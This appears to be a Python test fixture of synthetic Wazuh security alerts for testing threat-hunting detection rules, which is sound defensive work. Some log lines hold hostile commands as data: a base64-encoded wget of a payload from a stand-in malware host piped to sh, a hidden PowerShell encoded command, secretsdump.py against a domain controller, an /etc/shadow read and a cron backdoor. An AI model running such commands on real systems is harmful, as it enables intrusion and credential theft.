# tests/sample_alerts.py
from datetime import datetime, timedelta

now = datetime.utcnow()


# ─────────────────────────────────────────────────────────────────────────────
# ORIGINAL SCENARIOS (unchanged — Wazuh rule-ID rules)
# ─────────────────────────────────────────────────────────────────────────────

brute_force_scenario = [
    *[{
        "id": f"alert-{i}",
        "timestamp": (now - timedelta(seconds=60-i*10)).isoformat(),
        "rule": {"id": "5710", "description": "SSH authentication failed", "level": "5"},
        "agent": {"name": "ubuntu-target"},
        "data": {"srcip": "192.168.1.100"},
        "full_log": f"Failed password for root from 192.168.1.100"
    } for i in range(6)],
    {
        "id": "alert-success",
        "timestamp": now.isoformat(),
        "rule": {"id": "5715", "description": "SSH authentication success", "level": "3"},
        "agent": {"name": "ubuntu-target"},
        "data": {"srcip": "192.168.1.100"},
        "full_log": "Accepted password for root from 192.168.1.100"
    }
]

port_scan_scenario = [
    {
        "id": "scan-001",
        "timestamp": now.isoformat(),
        "rule": {"id": "40101", "description": "Nmap scan detected", "level": "6"},
        "agent": {"name": "ubuntu-target"},
        "data": {"srcip": "10.0.0.55"},
        "full_log": "Nmap scan detected from 10.0.0.55"
    }
]

lateral_movement_scenario = [
    {
        "id": "lat-1",
        "timestamp": (now - timedelta(seconds=30)).isoformat(),
        "rule": {"id": "5715", "description": "SSH authentication success", "level": "3"},
        "agent": {"name": "ubuntu-target-1"},
        "data": {"srcip": "192.168.1.100"},
        "full_log": "Accepted password for root from 192.168.1.100"
    },
    {
        "id": "lat-2",
        "timestamp": now.isoformat(),
        "rule": {"id": "5715", "description": "SSH authentication success", "level": "3"},
        "agent": {"name": "ubuntu-target-2"},
        "data": {"srcip": "192.168.1.100"},
        "full_log": "Accepted password for root from 192.168.1.100"
    }
]

priv_esc_after_brute_scenario = [
    *[{
        "id": f"peb-{i}",
        "timestamp": (now - timedelta(seconds=90-i*10)).isoformat(),
        "rule": {"id": "5710", "description": "SSH authentication failed", "level": "5"},
        "agent": {"name": "ubuntu-target"},
        "data": {"srcip": "192.168.1.200"},
        "full_log": "Failed password for root from 192.168.1.200"
    } for i in range(4)],
    {
        "id": "peb-login",
        "timestamp": (now - timedelta(seconds=20)).isoformat(),
        "rule": {"id": "5715", "description": "SSH authentication success", "level": "3"},
        "agent": {"name": "ubuntu-target"},
        "data": {"srcip": "192.168.1.200"},
        "full_log": "Accepted password for root from 192.168.1.200"
    },
    {
        "id": "peb-esc",
        "timestamp": now.isoformat(),
        "rule": {"id": "5902", "description": "Sudo privilege escalation", "level": "8"},
        "agent": {"name": "ubuntu-target"},
        "data": {"srcip": "192.168.1.200"},
        "full_log": "sudo: root ran command as root"
    }
]

exfiltration_scenario = [
    {
        "id": "exf-login",
        "timestamp": (now - timedelta(seconds=60)).isoformat(),
        "rule": {"id": "5715", "description": "SSH authentication success", "level": "3"},
        "agent": {"name": "ubuntu-target"},
        "data": {"srcip": "192.168.1.150"},
        "full_log": "Accepted password for root from 192.168.1.150"
    },
    *[{
        "id": f"exf-file-{i}",
        "timestamp": (now - timedelta(seconds=50-i*10)).isoformat(),
        "rule": {"id": "554", "description": "New file added to system", "level": "5"},
        "agent": {"name": "ubuntu-target"},
        "data": {"srcip": "192.168.1.150"},
        "full_log": f"New file created: /tmp/data{i}.zip"
    } for i in range(3)]
]

persistence_scenario = [
    {
        "id": "per-esc",
        "timestamp": (now - timedelta(seconds=40)).isoformat(),
        "rule": {"id": "5902", "description": "Sudo privilege escalation", "level": "8"},
        "agent": {"name": "ubuntu-target"},
        "data": {"srcip": "192.168.1.175"},
        "full_log": "sudo: attacker ran command as root"
    },
    {
        "id": "per-file",
        "timestamp": (now - timedelta(seconds=20)).isoformat(),
        "rule": {"id": "554", "description": "New file added to system", "level": "5"},
        "agent": {"name": "ubuntu-target"},
        "data": {"srcip": "192.168.1.175"},
        "full_log": "New file created: /etc/cron.d/backdoor"
    },
    {
        "id": "per-proc",
        "timestamp": now.isoformat(),
        "rule": {"id": "5104", "description": "Suspicious process created", "level": "7"},
        "agent": {"name": "ubuntu-target"},
        "data": {"srcip": "192.168.1.175"},
        "full_log": "Suspicious process spawned: /bin/bash -i"
    }
]


# ─────────────────────────────────────────────────────────────────────────────
# NEW SCENARIOS — Threat Hunting Rules
# Each one is designed to trigger a specific hunt rule from threat_hunting_rules.py
# ─────────────────────────────────────────────────────────────────────────────

# ── Hunt Rule 1: C2 Beaconing Behavior ───────────────────────────────────────
# Same IP sends 8 alerts with a very regular ~20s interval (low jitter)
hunt_beaconing_scenario = [
    {
        "id": f"beacon-{i}",
        "timestamp": (now - timedelta(seconds=(7-i)*20)).isoformat(),
        "rule": {"id": "31101", "description": "Web server 400 error code", "level": "5"},
        "agent": {"name": "ubuntu-target"},
        "data": {"srcip": "10.10.10.77", "dstip": "192.168.1.10"},
        "full_log": f"GET /check HTTP/1.1 400 from 10.10.10.77 ua:go-http-client/1.1"
    }
    for i in range(8)
]

# ── Hunt Rule 2: Off-Hours Login ──────────────────────────────────────────────
# Login timestamped at 02:30 UTC — within the 01:00–05:00 off-hours window
_offhours_time = now.replace(hour=2, minute=30, second=0, microsecond=0)
hunt_offhours_scenario = [
    {
        "id": "offhours-1",
        "timestamp": _offhours_time.isoformat(),
        "rule": {"id": "5715", "description": "SSH authentication success", "level": "3"},
        "agent": {"name": "ubuntu-target"},
        "data": {"srcip": "203.0.113.42"},
        "full_log": "Accepted password for admin from 203.0.113.42 — session opened for user admin"
    }
]

# ── Hunt Rule 3: Offensive Tool User-Agent ────────────────────────────────────
# Web logs with curl, sqlmap, nikto signatures
hunt_useragent_scenario = [
    {
        "id": "ua-curl",
        "timestamp": (now - timedelta(seconds=30)).isoformat(),
        "rule": {"id": "31101", "description": "Web server request", "level": "3"},
        "agent": {"name": "ubuntu-web"},
        "data": {"srcip": "10.0.0.99"},
        "full_log": 'GET /admin HTTP/1.1 200 from 10.0.0.99 ua:curl/7.88.1'
    },
    {
        "id": "ua-sqlmap",
        "timestamp": (now - timedelta(seconds=15)).isoformat(),
        "rule": {"id": "31101", "description": "Web server request", "level": "3"},
        "agent": {"name": "ubuntu-web"},
        "data": {"srcip": "10.0.0.99"},
        "full_log": "GET /login?id=1' HTTP/1.1 500 ua:sqlmap/1.7"
    },
    {
        "id": "ua-nikto",
        "timestamp": now.isoformat(),
        "rule": {"id": "31101", "description": "Web server request", "level": "3"},
        "agent": {"name": "ubuntu-web"},
        "data": {"srcip": "10.0.0.99"},
        "full_log": "GET /etc/passwd HTTP/1.1 404 ua:Nikto/2.1.6"
    }
]

# ── Hunt Rule 4: Internal Network Reconnaissance ──────────────────────────────
# Same IP hitting 3 different agents within 3 minutes
hunt_internal_recon_scenario = [
    {
        "id": f"recon-{i}",
        "timestamp": (now - timedelta(seconds=30-i*10)).isoformat(),
        "rule": {"id": "5710", "description": "SSH authentication failed", "level": "5"},
        "agent": {"name": f"ubuntu-target-{i}"},
        "data": {"srcip": "192.168.1.99"},
        "full_log": f"Failed password for root from 192.168.1.99 port 22"
    }
    for i in range(3)
]

# ── Hunt Rule 5: Cron / Persistence Mechanism ─────────────────────────────────
# Log lines referencing crontab and systemctl enable
hunt_cron_scenario = [
    {
        "id": "cron-1",
        "timestamp": (now - timedelta(seconds=20)).isoformat(),
        "rule": {"id": "550", "description": "File integrity monitoring", "level": "7"},
        "agent": {"name": "ubuntu-target"},
        "data": {"srcip": "192.168.1.175"},
        "full_log": "File modified: /etc/cron.d/update — crontab entry added: * * * * * /tmp/.hidden"
    },
    {
        "id": "cron-2",
        "timestamp": now.isoformat(),
        "rule": {"id": "5104", "description": "Suspicious process created", "level": "7"},
        "agent": {"name": "ubuntu-target"},
        "data": {"srcip": "192.168.1.175"},
        "full_log": "Process: systemctl enable malicious.service — systemd timer registered"
    }
]

# ── Hunt Rule 6: High-Volume Outbound Contact ─────────────────────────────────
# 6 high-level alerts all targeting the same external IP (possible exfil)
hunt_outbound_scenario = [
    {
        "id": f"outbound-{i}",
        "timestamp": (now - timedelta(seconds=50-i*10)).isoformat(),
        "rule": {"id": "5902", "description": "Outbound connection to external host", "level": "8"},
        "agent": {"name": "ubuntu-target"},
        "data": {"srcip": "192.168.1.50", "dstip": "198.51.100.7"},
        "full_log": f"Large outbound transfer to 198.51.100.7 — {(i+1)*100}MB sent"
    }
    for i in range(6)
]

# ── Hunt Rule 7: Command Obfuscation / Encoding ───────────────────────────────
# base64 blob and PowerShell encoded command in process logs
hunt_obfuscation_scenario = [
    {
        "id": "obfus-1",
        "timestamp": (now - timedelta(seconds=15)).isoformat(),
        "rule": {"id": "5104", "description": "Suspicious process created", "level": "7"},
        "agent": {"name": "ubuntu-target"},
        "data": {"srcip": "192.168.1.88"},
        "full_log": "bash -c 'echo d2dldCBodHRwOi8vbWFsd2FyZS5leGFtcGxlL3BheWxvYWQuc2ggLU8gL3RtcC8uc2g= | base64 -d | sh'"
    },
    {
        "id": "obfus-2",
        "timestamp": now.isoformat(),
        "rule": {"id": "5104", "description": "Suspicious process created", "level": "7"},
        "agent": {"name": "ubuntu-target"},
        "data": {"srcip": "192.168.1.88"},
        "full_log": "powershell.exe -NoP -NonI -W Hidden -Enc JABjAGwAaQBlAG4AdAAgAD0AIABOAGUAdwAtAE8AYgBqAGUAYwB0AA=="
    }
]

# ── Hunt Rule 8: Credential Dumping ──────────────────────────────────────────
# /etc/shadow access and mimikatz reference in audit logs
hunt_creddump_scenario = [
    {
        "id": "cred-1",
        "timestamp": (now - timedelta(seconds=20)).isoformat(),
        "rule": {"id": "5715", "description": "Privileged file access", "level": "10"},
        "agent": {"name": "ubuntu-target"},
        "data": {"srcip": "192.168.1.200"},
        "full_log": "open() syscall on /etc/shadow by process python3 (pid 4412) — read access"
    },
    {
        "id": "cred-2",
        "timestamp": now.isoformat(),
        "rule": {"id": "5902", "description": "Suspicious tool execution", "level": "9"},
        "agent": {"name": "ubuntu-target"},
        "data": {"srcip": "192.168.1.200"},
        "full_log": "Process executed: secretsdump.py -just-dc-ntlm DOMAIN/admin@192.168.1.1"
    }
]


# ─────────────────────────────────────────────────────────────────────────────
# Exports
# ─────────────────────────────────────────────────────────────────────────────

# All original Wazuh-ID rule scenarios
WAZUH_SCENARIOS = (
    brute_force_scenario +
    port_scan_scenario +
    lateral_movement_scenario +
    priv_esc_after_brute_scenario +
    exfiltration_scenario +
    persistence_scenario
)

# All new threat hunting rule scenarios
HUNT_SCENARIOS = (
    hunt_beaconing_scenario +
    hunt_offhours_scenario +
    hunt_useragent_scenario +
    hunt_internal_recon_scenario +
    hunt_cron_scenario +
    hunt_outbound_scenario +
    hunt_obfuscation_scenario +
    hunt_creddump_scenario
)

# Everything combined
ALL_SCENARIOS = WAZUH_SCENARIOS + HUNT_SCENARIOS